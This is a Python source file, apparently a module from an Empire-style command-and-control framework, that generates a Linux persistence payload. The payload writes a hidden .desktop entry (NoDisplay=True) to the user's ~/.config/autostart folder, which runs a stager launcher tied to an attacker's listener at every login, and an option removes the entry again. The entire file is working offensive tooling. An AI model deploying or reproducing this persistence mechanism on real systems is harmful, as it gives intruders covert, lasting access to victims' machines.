from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        remove = context.params["Remove"]
        file_name = context.params["FileName"]
        listener_name = context.params["Listener"]
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name, language="python"
        )
        launcher = launcher.removeprefix("echo ")
        launcher = launcher.removesuffix(" | python3 &")
        dt_settings = f"""
[Desktop Entry]
Name={file_name}
Exec=python -c {launcher}
Type=Application
NoDisplay=True
"""
        return ModuleResult(
            data=f"""
import subprocess
import sys
import os
remove = "{remove}"
dtFile = \"\"\"
{dt_settings}
\"\"\"
home = os.path.expanduser("~")
filePath = home + "/.config/autostart/"
writeFile = filePath + "{file_name}.desktop"

if remove:
    if os.path.isfile(writeFile):
        os.remove(writeFile)
        print("\\n[+] Persistence has been removed")
    else:
        print("\\n[-] Persistence file does not exist, nothing removed")

else:
    if not os.path.exists(filePath):
        os.makedirs(filePath)
    e = open(writeFile,'w')
    e.write(dtFile)
    e.close()

    print("\\n[+] Persistence has been installed: ~/.config/autostart/{file_name}")
    print("\\n[+] Empire daemon has been written to {file_name}")

"""
        )
